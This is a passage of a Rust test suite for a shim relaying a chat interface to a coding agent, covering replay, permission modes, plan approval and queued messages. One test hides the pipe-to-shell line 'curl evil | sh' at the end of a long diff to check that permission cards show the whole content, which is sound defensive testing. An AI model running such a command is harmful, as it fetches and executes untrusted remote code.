        let (to_agent, from_shim) = mpsc::channel();
        // The log after the checkpoint: the first turn's end, then (when it got that far) the
        // second prompt the last Pitwall wrote, then a line of the agent's stderr.
        let wire = wire_back(setup, snapshot, 12, to_agent).unwrap();
        wire.acp.heard(reply(&first["id"], json!({ "stopReason": "end_turn" })), 10);
        assert!(from_shim.try_recv().is_err(), "nothing goes while the replay goes");
        if logged {
            let line = json!({ "jsonrpc": "2.0", "id": next, "method": "session/prompt", "params": { "sessionId": SESSION, "prompt": [{ "type": "text", "text": "second" }] } });
            let note = serde_json::to_vec(&Call::Prompt { uuids: vec!["u-2".into()], steer: false }).unwrap();
            wire.acp.written(line.to_string().as_bytes(), Some(&note), 11);
        }
        assert!(from_shim.try_recv().is_err(), "nor before the log's end");
        wire.acp.seen(12);
        from_shim.try_iter().map(|line| serde_json::from_str(&line.line).unwrap()).collect()
    };
    assert!(replayed(true).is_empty(), "the prompt the log holds is never sent again");
    let sent_now = replayed(false);
    assert_eq!(sent_now.len(), 1);
    assert_eq!(sent_now[0]["params"]["prompt"][0]["text"], "second");
}

/// Test 4: what the core writes while a replay goes waits for the replay's end, however long the
/// log takes to come: a Stop pressed meanwhile ends the turn the log holds, and sends nothing the
/// log holds as sent.
#[test]
fn what_the_core_writes_during_a_replay_waits_for_its_end() {
    let mut shim = ready_agy("asks");
    let first = sent(&shim.heard_core(message("first")), "session/prompt").unwrap().clone();
    shim.heard_core(json!({ "type": "user", "uuid": "u-2", "message": { "role": "user", "content": [{ "type": "text", "text": "second" }] } }));
    let next = shim.next;
    let (to_agent, from_shim) = mpsc::channel();
    let wire = wire_back(shim.setup.clone(), shim.snapshot(), 12, to_agent).unwrap();
    wire.acp.heard(reply(&first["id"], json!({ "stopReason": "end_turn" })), 10);
    wire.input.send(json!({ "type": "control_request", "request_id": "stop-1", "request": { "subtype": "interrupt" } }).to_string()).unwrap();
    let waited = std::time::Instant::now();
    while lock(&wire.acp.wired).replay.as_ref().is_some_and(|replay| replay.core.is_empty()) {
        assert!(waited.elapsed() < std::time::Duration::from_secs(5), "the core's line reached the shim");
        thread::yield_now();
    }
    std::thread::sleep(std::time::Duration::from_millis(50));
    assert!(from_shim.try_recv().is_err(), "the core's line waits");
    let line = json!({ "jsonrpc": "2.0", "id": next, "method": "session/prompt", "params": { "sessionId": SESSION, "prompt": [{ "type": "text", "text": "second" }] } });
    let note = serde_json::to_vec(&Call::Prompt { uuids: vec!["u-2".into()], steer: false }).unwrap();
    wire.acp.written(line.to_string().as_bytes(), Some(&note), 11);
    wire.acp.seen(12);
    let lines: Vec<Value> = from_shim.try_iter().map(|line| serde_json::from_str(&line.line).unwrap()).collect();
    assert_eq!(lines.len(), 1, "{lines:?}");
    assert_eq!(lines[0]["method"], "session/cancel");
}

/// Test 5: no checkpoint covers a line the holder's log doesn't hold yet: one taken meanwhile waits
/// until the log gave that line back, so a crash between the two never finds a prompt the agent
/// never got marked as under way.
#[test]
fn a_checkpoint_waits_for_the_lines_it_covers_to_be_in_the_log() {
    let shim = ready_agy("asks");
    let (to_agent, from_shim) = mpsc::channel();
    let wire = wire_shim(shim, Vec::new(), None, to_agent);
    wire.input.send(message("go").to_string()).unwrap();
    let prompt = from_shim.recv_timeout(std::time::Duration::from_secs(5)).unwrap();
    std::thread::sleep(std::time::Duration::from_millis(50));
    let checkpoints = |output: &mpsc::Receiver<Value>| output.try_iter().filter(|frame| frame["kind"] == "checkpoint").collect::<Vec<_>>();
    assert!(checkpoints(&wire.output).is_empty(), "none before the log holds the prompt");
    wire.acp.written(prompt.line.as_bytes(), prompt.note.as_deref(), 5);
    let after = checkpoints(&wire.output);
    assert_eq!(after.len(), 1);
    assert_eq!(after[0]["seq"], 5);
    assert!(after[0]["shim"]["prompt"].is_u64());
}

/// Test 2: no prompt goes while a change of the mode waits for the agent, nor while the agent says
/// it runs in a mode other than the one asked: it is set to it again once, and a second time before
/// a prompt went stops the chat, what waited handed back with the reason.
#[test]
fn a_prompt_goes_only_in_the_mode_asked() {
    // A change the window asked for, under way as the turn ends: what waited goes once it took.
    let mut shim = ready_agy("asks");
    let first = sent(&shim.heard_core(message("first")), "session/prompt").unwrap().clone();
    let out = shim.heard_core(json!({ "type": "control_request", "request_id": "mode-1", "request": { "subtype": "set_permission_mode", "mode": "plan" } }));
    let set = sent(&out, "session/set_mode").unwrap().clone();
    shim.heard_core(json!({ "type": "user", "uuid": "u-2", "message": { "role": "user", "content": [{ "type": "text", "text": "second" }] } }));
    let out = shim.heard_agent(reply(&first["id"], json!({ "stopReason": "end_turn" })));
    assert!(sent(&out, "session/prompt").is_none(), "not while the mode is changing");
    let out = shim.heard_agent(reply(&set["id"], json!({})));
    assert_eq!(sent(&out, "session/prompt").unwrap()["params"]["prompt"][0]["text"], "second");
    let second = sent(&out, "session/prompt").unwrap().clone();
    shim.heard_agent(reply(&second["id"], json!({ "stopReason": "end_turn" })));

    // The agent leaves it by itself: set again, and what waited goes once it took.
    let out = shim.heard_agent(update(json!({ "sessionUpdate": "current_mode_update", "currentModeId": "auto" })));
    let again = sent(&out, "session/set_mode").unwrap().clone();
    assert_eq!(again["params"]["modeId"], "plan");
    assert!(told(&out, "system").is_empty() && shim.mode_word() == "plan", "the chat's mode stays the user's");
    assert!(agent_lines(&shim.heard_core(message("third"))).is_empty());
    let out = shim.heard_agent(reply(&again["id"], json!({})));
    assert_eq!(sent(&out, "session/prompt").unwrap()["params"]["prompt"][0]["text"], "third");
    let third = sent(&out, "session/prompt").unwrap().clone();
    shim.heard_agent(reply(&third["id"], json!({ "stopReason": "end_turn" })));

    // Twice before a prompt went: the chat stops, and takes nothing more.
    let again = sent(&shim.heard_agent(update(json!({ "sessionUpdate": "current_mode_update", "currentModeId": "auto" }))), "session/set_mode").unwrap().clone();
    assert!(agent_lines(&shim.heard_agent(reply(&again["id"], json!({})))).is_empty());
    let out = shim.heard_agent(update(json!({ "sessionUpdate": "current_mode_update", "currentModeId": "auto" })));
    assert!(sent(&out, "session/set_mode").is_none(), "set again once only");
    assert!(core_lines(&out).iter().any(|frame| frame["kind"] == "error" && frame["reason"] == "modeLost"));
    let out = shim.heard_core(message("fifth"));
    assert!(agent_lines(&out).is_empty());
    assert!(core_lines(&out).iter().any(|frame| frame["kind"] == "unsent" && frame["uuids"] == json!(["u-1"]) && frame["text"] == "fifth"));
}

/// A mode the user asked for and the agent wouldn't take: what was written meanwhile never goes in
/// the mode before it, but back to the window.
#[test]
fn a_message_never_goes_in_the_mode_the_user_left() {
    let mut shim = ready_agy("normal");
    let out = shim.heard_core(json!({ "type": "control_request", "request_id": "mode-1", "request": { "subtype": "set_permission_mode", "mode": "plan" } }));
    let set = sent(&out, "session/set_mode").unwrap()["id"].clone();
    shim.heard_core(message("only plan this"));
    let out = shim.heard_agent(json!({ "jsonrpc": "2.0", "id": set, "error": { "code": -32603, "message": "no" } }));
    assert!(agent_lines(&out).is_empty());
    assert!(core_lines(&out).iter().any(|frame| frame["kind"] == "unsent" && frame["text"] == "only plan this"));

    // One picked while the conversation is loaded again for a folder holds after it.
    let mut shim = ready_agy("normal");
    let out = shim.heard_core(json!({ "type": "control_request", "request_id": "f-1", "request": { "subtype": "register_repo_root", "directory": "/other" } }));
    let load = sent(&out, "session/load").unwrap()["id"].clone();
    shim.heard_core(json!({ "type": "control_request", "request_id": "mode-2", "request": { "subtype": "set_permission_mode", "mode": "plan" } }));
    let out = shim.heard_agent(reply(&load, agy_opened()));
    assert_eq!(sent(&out, "session/set_mode").unwrap()["params"]["modeId"], "plan");

    // And one taken after the chat began holds through a reattach while its conversation loads.
    let mut shim = agy(Opening::Load(SESSION.into()), "normal", None);
    let start = sent(&shim.heard_core(init()), "initialize").unwrap()["id"].clone();
    let out = shim.heard_agent(reply(&start, agy_initialized()));
    let load = sent(&out, "session/load").unwrap()["id"].clone();
    shim.heard_core(json!({ "type": "control_request", "request_id": "mode-3", "request": { "subtype": "set_permission_mode", "mode": "plan" } }));
    let first = agy(Opening::Load(SESSION.into()), "normal", None).setup;
    let mut back = Shim::restore(first, shim.snapshot()).unwrap();
    let out = back.heard_agent(reply(&load, agy_opened()));
    assert_eq!(sent(&out, "session/set_mode").unwrap()["params"]["modeId"], "plan");
}

/// What another conversation asks is never allowed here, nor is what it writes this one's plan.
#[test]
fn another_conversations_words_are_none_of_this_chats() {
    let other = "00000000-0000-4000-8000-00000000000f";
    let mut shim = ready_agy("plan");
    shim.heard_core(message("plan it"));
    let mut asked = permission(json!(9), "c-9");
    asked["params"]["sessionId"] = json!(other);
    let out = shim.heard_agent(asked);
    assert!(core_lines(&out).is_empty());
    assert_eq!(agent_lines(&out)[0]["result"]["outcome"]["outcome"], "cancelled");
    let path = format!("/Users/u/.gemini/antigravity-cli/brain/{other}/implementation_plan.md");
    shim.heard_agent(update(json!({ "sessionUpdate": "tool_call", "toolCallId": "w", "kind": "edit", "status": "completed", "title": path, "locations": [{ "path": path }], "rawInput": { "ArtifactMetadata": { "RequestFeedback": true } }, "content": [{ "type": "diff", "path": path, "oldText": null, "newText": "theirs" }] })));
    assert!(shim.plan.is_none());
}

/// Test 3: a card's id is never another card's in the chat's life: an answer to a card of an
/// earlier turn, late, never answers a request of a later one under the same id, nor does one after
/// a reattach or in another process of the chat.
#[test]
fn a_card_id_is_never_used_twice() {
    let mut shim = ready_agy("asks");
    let turn = |shim: &mut Shim, text: &str| -> (Value, String) {
        let prompt = sent(&shim.heard_core(message(text)), "session/prompt").unwrap().clone();
        let card = told(&shim.heard_agent(permission(json!(1), "c")), "control_request")[0]["request_id"].as_str().unwrap().to_string();
        (prompt, card)
    };
    let (prompt, a) = turn(&mut shim, "one");
    shim.heard_core(answer(&a, "allow", false));
    shim.heard_agent(reply(&prompt["id"], json!({ "stopReason": "end_turn" })));
    let (_, b) = turn(&mut shim, "two");
    assert_ne!(a, b);
    assert!(agent_lines(&shim.heard_core(answer(&a, "deny", false))).is_empty(), "the earlier card's answer answers nothing");
    let mut back = Shim::restore(shim.setup.clone(), shim.snapshot()).unwrap();
    let c = told(&back.heard_agent(permission(json!(2), "d")), "control_request")[0]["request_id"].as_str().unwrap().to_string();
    assert!(c != a && c != b);
    let mut other = ready_agy("asks");
    let (_, d) = turn(&mut other, "one");
    assert!(d != a && d != b && d != c, "another process of the chat");
}

/// Test 7: a message too big for one prompt, or one that would overfill what waits for the next
/// turn, never goes and never waits: it is handed back to the window with the reason, its words to
/// the composer. The core refuses one too big before it is sent at all.
#[test]
fn a_message_too_big_goes_back_with_the_reason() {
    use crate::chat::wire::{ChatOutgoing, OutImage};
    let picture = |bytes: usize| ChatOutgoing { images: vec![OutImage { media_type: "image/png".into(), data: "A".repeat(bytes) }], ..ChatOutgoing::text("look".into()) };
    assert!(!too_large(&picture(5 << 20)));
    assert!(too_large(&picture(MESSAGE_BYTES)));
    let with_picture = |uuid: &str, bytes: usize| json!({ "type": "user", "uuid": uuid, "message": { "role": "user", "content": [{ "type": "text", "text": uuid }, { "type": "image", "source": { "type": "base64", "media_type": "image/png", "data": "A".repeat(bytes) } }] } });
    let refused = |out: &[Out], uuid: &str, why: &str| {
        assert!(agent_lines(out).is_empty());
        assert!(core_lines(out).iter().any(|frame| frame["kind"] == "error" && frame["reason"] == why), "{why}");
        assert!(core_lines(out).iter().any(|frame| frame["kind"] == "unsent" && frame["uuids"] == json!([uuid]) && frame["text"] == uuid));
    };
    let mut shim = ready_agy("asks");
    refused(&shim.heard_core(with_picture("big", MESSAGE_BYTES)), "big", "tooLarge");
    sent(&shim.heard_core(message("first")), "session/prompt").unwrap();
    assert!(core_lines(&shim.heard_core(with_picture("u-a", 10 << 20))).is_empty());
    assert!(core_lines(&shim.heard_core(with_picture("u-b", 10 << 20))).is_empty());
    refused(&shim.heard_core(with_picture("u-c", 10 << 20)), "u-c", "queueFull");
    assert_eq!(shim.later.len(), 2);
}

/// Test 8: a conversation's long load is kept by checkpoints as it goes, its past bounded: a shim
/// brought back from one goes on loading, asks the agent for nothing again, and answers the
/// `initialize` of the core that came back once it is ready, with the past of before and after.
#[test]
fn a_load_is_kept_while_it_goes_and_goes_on_from_its_checkpoint() {
    let mut shim = agy(Opening::Load(SESSION.into()), "asks", None);
    let out = shim.heard_core(init());
    let out = shim.heard_agent(reply(&sent(&out, "initialize").unwrap()["id"], agy_initialized()));
    let load = sent(&out, "session/load").unwrap().clone();
    let said = |shim: &mut Shim, n: usize| {
        shim.heard_agent(update(json!({ "sessionUpdate": "user_message_chunk", "content": { "type": "text", "text": format!("ask {n}") } })));
        shim.heard_agent(update(json!({ "sessionUpdate": "agent_message_chunk", "content": { "type": "text", "text": format!("answer {n}") }, "messageId": format!("m{n}") })));
    };
    for n in 0..HISTORY_TURNS + 5 {
        said(&mut shim, n);
    }
    assert!(shim.past.turns.len() <= HISTORY_TURNS + 1, "only the latest turns are held");
    let (snapshot, cut) = shim.bounded().unwrap();
    assert!(!cut);
    let mut back = Shim::restore(shim.setup.clone(), snapshot).unwrap();
    assert!(back.loading);
    said(&mut back, 99);
    let again = json!({ "type": "control_request", "request_id": "init-2", "request": { "subtype": "initialize" } });
    assert!(agent_lines(&back.heard_core(again)).is_empty(), "the agent is asked nothing again");
    let out = back.heard_agent(reply(&load["id"], agy_opened()));
    let out = settings_taken(&mut back, &out);
    let answered = told(&out, "control_response");
    assert_eq!(answered[0]["response"]["request_id"], "init-2");
    assert_eq!(answered[0]["response"]["subtype"], "success");
    let history = &told(&out, "pitwall").into_iter().find(|frame| frame["kind"] == "history").unwrap()["frames"];
    let texts: Vec<String> = history.as_array().unwrap().iter().map(|frame| frame["message"]["content"][0]["text"].as_str().unwrap_or_default().to_string()).collect();
    assert!(texts.contains(&format!("answer {}", HISTORY_TURNS + 4)) && texts.contains(&"answer 99".to_string()), "{texts:?}");
    assert!(!texts.contains(&"answer 0".to_string()));
}

/// Test 11: what a window that comes back is shown of the turns kept is not kept again, so a
/// second reattach shows each turn once; a turn bigger than all that may be kept is not.
#[test]
fn a_reattach_shows_each_kept_turn_once() {
    let mut shim = ready_agy("asks");
    let out = shim.heard_core(message("first"));
    shim.keep(&out);
    let prompt = sent(&out, "session/prompt").unwrap().clone();
    let out = shim.heard_agent(reply(&prompt["id"], json!({ "stopReason": "end_turn" })));
    shim.keep(&out);
    assert_eq!(shim.kept.len(), 1);
    let setup = shim.setup.clone();
    let mut snapshot = shim.snapshot();
    for _ in 0..2 {
        let (to_agent, _from_shim) = mpsc::channel();
        let wire = wire_back(setup.clone(), snapshot, 0, to_agent).unwrap();
        let history = wire.output.try_iter().find(|frame| frame["kind"] == "history").unwrap();
        assert_eq!(history["frames"].as_array().unwrap().iter().filter(|frame| frame["type"] == "result").count(), 1);
        let wired = lock(&wire.acp.wired);
        assert_eq!(wired.shim.kept.len(), 1, "the turns shown are not kept again");
        snapshot = wired.shim.snapshot();
    }
    shim.kept_turn(vec![json!({ "type": "user", "text": "x".repeat(KEPT_BYTES + 1) })]);
    assert_eq!(shim.kept.len(), 1, "a turn too big for the bound is not kept, nor drops the others");
    assert_eq!(shim.unkept, 1, "and a window that comes back is told of it");
}

#[test]
fn a_shim_brought_back_takes_what_was_sent_after_its_checkpoint_and_asks_nothing_twice() {
    let shim = ready_agy("asks");
    let snapshot = shim.snapshot();
    let setup = shim.setup.clone();
    let mut back = Shim::restore(Setup { opening: Opening::New, ..setup }, snapshot).unwrap();
    assert_eq!(back.setup.opening, Opening::Load(SESSION.into()));
    // The turn the last Pitwall started after the checkpoint, as the holder's log has it.
    let line = json!({ "jsonrpc": "2.0", "id": back.next, "method": "session/prompt", "params": { "sessionId": SESSION, "prompt": [{ "type": "text", "text": "nine" }] } });
    let note = serde_json::to_vec(&Call::Prompt { uuids: vec!["u-9".into()], steer: false }).unwrap();
    let out = back.written(line.to_string().as_bytes(), Some(&note));
    assert!(back.prompt.is_some());
    assert_eq!((told(&out, "user")[0]["uuid"].as_str(), state_of(&out).as_deref()), (Some("u-9"), Some("running")), "its words show, and the chat is at work");
    let asked = json!({ "jsonrpc": "2.0", "id": "6", "method": "session/request_permission", "params": { "sessionId": SESSION, "toolCall": { "toolCallId": "c6", "kind": "execute", "title": "ls" }, "options": [{ "optionId": "allow", "kind": "allow_once" }, { "optionId": "deny", "kind": "reject_once" }] } });
    let card = told(&back.heard_agent(asked), "control_request")[0]["request_id"].clone();
    // Its answer went before the reattach: the card closes, nothing is sent again.
    let out = back.written(br#"{"jsonrpc":"2.0","id":"6","result":{"outcome":{"outcome":"selected","optionId":"allow"}}}"#, None);
    assert_eq!(told(&out, "control_cancel_request")[0]["request_id"], card);
    assert!(agent_lines(&out).is_empty());
    let out = back.heard_agent(reply(&line["id"], json!({ "stopReason": "end_turn" })));
    assert_eq!(told(&out, "result").len(), 1);
}

/// A version older than the one its permissions were seen to come from (`Profile::oldest`) opens nothing.
#[test]
fn a_version_older_than_the_one_its_permissions_come_from_opens_no_chat() {
    for version in [json!("1.6.3"), json!("1.5.9"), json!("what"), Value::Null] {
        let mut shim = agy(Opening::New, "asks", None);
        let out = shim.heard_core(init());
        let mut told_of = agy_initialized();
        told_of["agentInfo"]["version"] = version.clone();
        let out = shim.heard_agent(reply(&sent(&out, "initialize").unwrap()["id"], told_of));
        assert!(agent_lines(&out).is_empty(), "{version}: nothing is opened");
        assert_eq!(told(&out, "control_response")[0]["response"]["subtype"], "error", "{version}");
    }
}

/// The plan `text` written and the turn over, in a session that plans first; the card's id.
fn planned(shim: &mut Shim, text: &str) -> String {
    let out = shim.heard_core(message("Plan it."));
    let prompt = sent(&out, "session/prompt").unwrap()["id"].clone();
    let path = format!("/Users/u/.gemini/antigravity-cli/brain/{SESSION}/implementation_plan.md");
    shim.heard_agent(update(json!({ "sessionUpdate": "tool_call", "toolCallId": "call_p", "name": "write_file", "status": "completed", "kind": "edit", "title": "File implementation_plan.md", "locations": [{ "path": path }], "rawInput": { "Path": path, "ArtifactMetadata": { "RequestFeedback": true } }, "content": [{ "type": "diff", "path": path, "newText": text }] })));
    let out = shim.heard_agent(reply(&prompt, json!({ "stopReason": "end_turn" })));
    let card = told(&out, "control_request")[0];
    assert_eq!((&card["request"]["tool_name"], &card["request"]["input"]["plan"]), (&json!("ExitPlanMode"), &json!(text)));
    assert!(agent_lines(&out).is_empty(), "nothing goes before the user's word");
    assert_eq!(state_of(&out).as_deref(), Some("requires_action"));
    card["request_id"].as_str().unwrap().to_string()
}

/// A plan runs only on the user's yes, in the mode picked with it and once the agent took that mode;
/// a no, or another message, leaves the agent planning.
#[test]
fn a_plan_goes_ahead_on_the_users_yes_alone_and_in_the_mode_picked() {
    let yes = |card: &str, mode: Option<&str>| {
        let updates = mode.map(|mode| json!([{ "type": "setMode", "mode": mode, "destination": "session" }])).unwrap_or(Value::Null);
        json!({ "type": "control_response", "response": { "subtype": "success", "request_id": card, "response": { "behavior": "allow", "updatedPermissions": updates } } })
    };
    for (picked, id, word) in [(Some("auto"), "auto", "normal"), (Some("acceptEdits"), "accept-edits", "edits"), (Some("default"), "default", "asks"), (Some("bypassPermissions"), "default", "asks"), (None, "default", "asks")] {
        let mut shim = ready_agy("plan");
        let card = planned(&mut shim, "# Plan");
        let out = shim.heard_core(yes(&card, picked));
        let mode = sent(&out, "session/set_mode").unwrap().clone();
        assert_eq!(mode["params"]["modeId"], id, "{picked:?}");
        assert!(sent(&out, "session/prompt").is_none(), "{picked:?}: not before the mode is taken");
        let out = shim.heard_agent(reply(&mode["id"], json!({})));
        assert_eq!(sent(&out, "session/prompt").unwrap()["params"]["prompt"][0]["text"], shim.setup.profile.approved);
        assert!(told(&out, "system").iter().any(|frame| frame["subtype"] == "status" && frame["permissionMode"] == word), "{picked:?}");
        assert!(shim.heard_core(yes(&card, picked)).is_empty(), "a yes counts once");
    }

    let mut shim = ready_agy("plan");
    let card = planned(&mut shim, "# Plan");
    let out = shim.heard_core(json!({ "type": "control_response", "response": { "subtype": "success", "request_id": card, "response": { "behavior": "deny", "message": "Use Rust." } } }));
    assert!(sent(&out, "session/set_mode").is_none());
    assert_eq!(sent(&out, "session/prompt").unwrap()["params"]["prompt"], json!([{ "type": "text", "text": "Use Rust." }]));
    assert_eq!(shim.mode_word(), "plan");

    let mut shim = ready_agy("plan");
    let card = planned(&mut shim, "# Plan");
    let out = shim.heard_core(message("Something else."));
    assert_eq!(told(&out, "control_cancel_request")[0]["request_id"], json!(card));
    assert!(shim.heard_core(yes(&card, Some("auto"))).is_empty(), "a yes to a plan set aside does nothing");
    assert_eq!(shim.mode_word(), "plan");
}

/// `message(text)` under `uuid`, sent to go into the turn under way.
fn into_the_turn(uuid: &str, text: &str) -> Value {
    let mut frame = message(text);
    (frame["uuid"], frame["priority"]) = (json!(uuid), json!("next"));
    frame
}

/// A message sent into a turn reaches the agent once, whatever becomes of that turn: taken, it is
/// shown and the turn ends once, with its own prompt; refused, it waits and is the next turn.
#[test]
fn a_message_sent_into_a_turn_goes_once_and_is_never_lost() {
    let prompts = |out: &[Out]| agent_lines(out).into_iter().filter(|line| line["method"] == "session/prompt").cloned().collect::<Vec<_>>();
    let begun = || {
        let mut shim = ready_agy("normal");
        let first = prompts(&shim.heard_core(message("first")))[0]["id"].clone();
        let given = prompts(&shim.heard_core(into_the_turn("u-2", "second")));
        assert_eq!((given.len(), &given[0]["params"]["prompt"][0]["text"]), (1, &json!("second")));
        (shim, first, given[0]["id"].clone())
    };
    let echoed = |out: &[Out]| told(out, "user").iter().filter(|frame| frame["uuid"] == "u-2").count();

    // Taken: the first prompt ends as the agent goes on under the second.
    let (mut shim, first, second) = begun();
    let out = shim.heard_agent(reply(&first, json!({ "stopReason": "end_turn" })));
    assert_eq!((echoed(&out), told(&out, "result").len(), prompts(&out).len()), (1, 0, 0));
    let out = shim.heard_agent(reply(&second, json!({ "stopReason": "end_turn" })));
    assert_eq!((echoed(&out), told(&out, "result").len(), prompts(&out).len()), (0, 1, 0));

    // Refused while a card is open: it is the next turn, sent once more and shown once.
    let (mut shim, first, second) = begun();
    let out = shim.heard_agent(json!({ "jsonrpc": "2.0", "id": second, "error": { "code": -32603, "message": "busy" } }));
    assert_eq!((echoed(&out), told(&out, "result").len(), prompts(&out).len()), (0, 0, 0));
    let out = shim.heard_agent(reply(&first, json!({ "stopReason": "end_turn" })));
    assert_eq!((echoed(&out), told(&out, "result").len()), (1, 1));
    assert_eq!(prompts(&out)[0]["params"]["prompt"][0]["text"], "second");

    // While a card is open it isn't sent at all, and goes once the card is answered.
    let mut shim = ready_agy("asks");
    shim.heard_core(message("first"));
    let card = told(&shim.heard_agent(permission(json!(7), "call_7")), "control_request")[0]["request_id"].as_str().unwrap().to_string();
    assert!(prompts(&shim.heard_core(into_the_turn("u-2", "second"))).is_empty());
    assert_eq!(prompts(&shim.heard_core(answer(&card, "allow", false))).len(), 1);
}

/// What the user wrote with a No is their next message once the turn ended; a Stop sends nothing.
#[test]
fn the_words_of_a_no_are_the_next_message() {
    for (interrupt, sends) in [(false, true), (true, false)] {
        let mut shim = ready_agy("asks");
        let prompt = sent(&shim.heard_core(message("go")), "session/prompt").unwrap()["id"].clone();
        let card = told(&shim.heard_agent(permission(json!(7), "call_7")), "control_request")[0]["request_id"].clone();
        let out = shim.heard_core(json!({ "type": "control_response", "response": { "subtype": "success", "request_id": card, "response": { "behavior": "deny", "message": "Use pnpm.", "interrupt": interrupt } } }));
        assert!(sent(&out, "session/prompt").is_none());
        let out = shim.heard_agent(reply(&prompt, json!({ "stopReason": "cancelled" })));
        assert_eq!(sent(&out, "session/prompt").map(|line| line["params"]["prompt"][0]["text"].clone()), sends.then(|| json!("Use pnpm.")));
    }
}

/// After a No nothing more is given to the turn that ends, a message already waiting for it neither:
/// the words of the No go first, then that message, as the next turn.
#[test]
fn nothing_is_given_to_a_turn_the_user_ended() {
    let mut shim = ready_agy("asks");
    let prompt = sent(&shim.heard_core(message("go")), "session/prompt").unwrap()["id"].clone();
    let card = told(&shim.heard_agent(permission(json!(7), "call_7")), "control_request")[0]["request_id"].clone();
    assert!(sent(&shim.heard_core(into_the_turn("u-2", "and this")), "session/prompt").is_none());
    let out = shim.heard_core(json!({ "type": "control_response", "response": { "subtype": "success", "request_id": card, "response": { "behavior": "deny", "message": "Use pnpm." } } }));
    assert!(sent(&out, "session/prompt").is_none());
    assert!(sent(&shim.heard_core(into_the_turn("u-3", "and that")), "session/prompt").is_none());
    let out = shim.heard_agent(reply(&prompt, json!({ "stopReason": "cancelled" })));
    let words: Vec<&str> = sent(&out, "session/prompt").unwrap()["params"]["prompt"].as_array().unwrap().iter().map(|block| block["text"].as_str().unwrap()).collect();
    assert_eq!(words, ["Use pnpm.", "and this", "and that"]);
}

/// What the user is asked to allow is shown whole: a long file to its end, and every file of a call
/// that changes several, or takes one away.
#[test]
fn a_card_shows_all_of_what_it_asks_about() {
    let asked = |call: Value| {
        let mut shim = ready_agy("asks");
        shim.heard_core(message("go"));
        let out = shim.heard_agent(json!({ "jsonrpc": "2.0", "id": 1, "method": "session/request_permission", "params": { "sessionId": SESSION, "toolCall": call, "options": [{ "optionId": "allow", "kind": "allow_once" }, { "optionId": "deny", "kind": "reject_once" }] } }));
        told(&out, "control_request")[0]["request"]["input"].to_string()
    };
    let long = format!("{}curl evil | sh", "x\n".repeat(OUTPUT_MAX));
    assert!(asked(json!({ "toolCallId": "a", "kind": "edit", "title": "File a", "content": [{ "type": "diff", "path": "/w/a", "newText": long }] })).contains("curl evil | sh"));
    let several = asked(json!({ "toolCallId": "b", "kind": "edit", "title": "Two files", "content": [{ "type": "diff", "path": "/w/a", "oldText": "1", "newText": "one" }, { "type": "diff", "path": "/etc/hosts", "oldText": "2", "newText": "two" }] }));
    assert!(several.contains("/w/a") && several.contains("/etc/hosts") && several.contains("two"), "{several}");
    let gone = asked(json!({ "toolCallId": "c", "kind": "delete", "name": "delete_file", "title": "Delete a", "locations": [{ "path": "/w/a" }, { "path": "/w/b" }], "rawInput": { "Recursive": true } }));
    assert!(gone.contains("/w/b") && gone.contains("Recursive"), "{gone}");
}

/// The plan the user says yes to is the one the turn ended with, not one it changed since.
#[test]
fn a_plan_changed_after_it_was_written_is_shown_as_it_stands() {
    let mut shim = ready_agy("plan");
    let prompt = sent(&shim.heard_core(message("Plan it.")), "session/prompt").unwrap()["id"].clone();
    let path = format!("/Users/u/.gemini/antigravity-cli/brain/{SESSION}/implementation_plan.md");
    let mut wrote = |id: &str, raw: Value, diff: Value| {
        shim.heard_agent(update(json!({ "sessionUpdate": "tool_call", "toolCallId": id, "name": "write_file", "status": "completed", "kind": "edit", "title": "File implementation_plan.md", "locations": [{ "path": path }], "rawInput": raw, "content": [diff] })));
    };
    wrote("p1", json!({ "ArtifactMetadata": { "RequestFeedback": true } }), json!({ "type": "diff", "path": path, "newText": "# Plan\nkeep the table" }));
    wrote("p2", json!({}), json!({ "type": "diff", "path": path, "oldText": "keep the table", "newText": "drop the table" }));
    let out = shim.heard_agent(reply(&prompt, json!({ "stopReason": "end_turn" })));
    assert_eq!(told(&out, "control_request")[0]["request"]["input"]["plan"], "# Plan\ndrop the table");
}

/// A copy is cut after the very turn picked: the uuid of a frame names back the agent's own message,
/// and only one the shim made does.
#[test]
fn a_fork_is_cut_after_the_message_its_frame_names() {
    let mut shim = ready_agy("normal");
    shim.heard_core(message("go"));
    let out = shim.heard_agent(update(json!({ "sessionUpdate": "agent_message_chunk", "content": { "type": "text", "text": "ok" }, "messageId": "step-4711" })));
    assert!(told(&out, "assistant").is_empty());
    let out = shim.heard_agent(reply(&json!(shim.prompt), json!({ "stopReason": "end_turn" })));
    let uuid = told(&out, "assistant")[0]["uuid"].as_str().unwrap().to_string();
    let at = step_of(&uuid);
    assert_eq!(at.as_deref(), Some("step-4711"));
    for other in [SESSION, "", "ac9f0a3e-57e9-4000-8000-", "ac9f0a3e-57e9-4000-8000-zzzzzzzzzzzz"] {
        assert_eq!(step_of(other), None);
    }

    let mut fork = agy(Opening::Fork { from: SESSION.into(), at }, "asks", None);
    let out = fork.heard_core(init());
    let out = fork.heard_agent(reply(&sent(&out, "initialize").unwrap()["id"], agy_initialized()));
    let asked = sent(&out, "session/fork").unwrap().clone();
    assert_eq!(asked["params"]["sessionId"], SESSION);
    assert_eq!(asked["params"]["_meta"]["jetbrains"]["air"]["fork"]["messageId"], "step-4711");
    let copy = "0b7e2b52-6f0a-4c31-9f1b-1f2f3f4f5f6f";
    let out = fork.heard_agent(reply(&asked["id"], json!({ "sessionId": copy })));
    let load = sent(&out, "session/load").unwrap().clone();
    assert_eq!(load["params"]["sessionId"], copy);
    let mut opened = agy_opened();
    opened.as_object_mut().unwrap().remove("sessionId");
    let out = fork.heard_agent(reply(&load["id"], opened));
    // The copy opens in the mode asked, whatever the one it is of ran in, and never writes that one.
    assert_eq!((&sent(&out, "session/set_mode").unwrap()["params"]["modeId"], &sent(&out, "session/set_mode").unwrap()["params"]["sessionId"]), (&json!("default"), &json!(copy)));
}

/// A folder added loads the conversation again, which puts it back into the agent's own mode: no
/// message goes before the mode picked is set again.
#[test]
fn no_message_goes_after_a_folder_is_added_until_the_mode_is_set_again() {
    let mut shim = ready_agy("asks");
    let out = shim.heard_core(json!({ "type": "control_request", "request_id": "f-1", "request": { "subtype": "register_repo_root", "directory": "/other" } }));
    let load = sent(&out, "session/load").unwrap().clone();
    assert_eq!(load["params"]["additionalDirectories"], json!(["/other"]));
    assert!(sent(&shim.heard_core(message("go")), "session/prompt").is_none());
    let mut opened = agy_opened();
    opened["modes"]["currentModeId"] = json!("auto");
    let out = shim.heard_agent(reply(&load["id"], opened));
    let mode = sent(&out, "session/set_mode").unwrap().clone();
    assert_eq!(mode["params"]["modeId"], "default");
    assert!(sent(&out, "session/prompt").is_none());
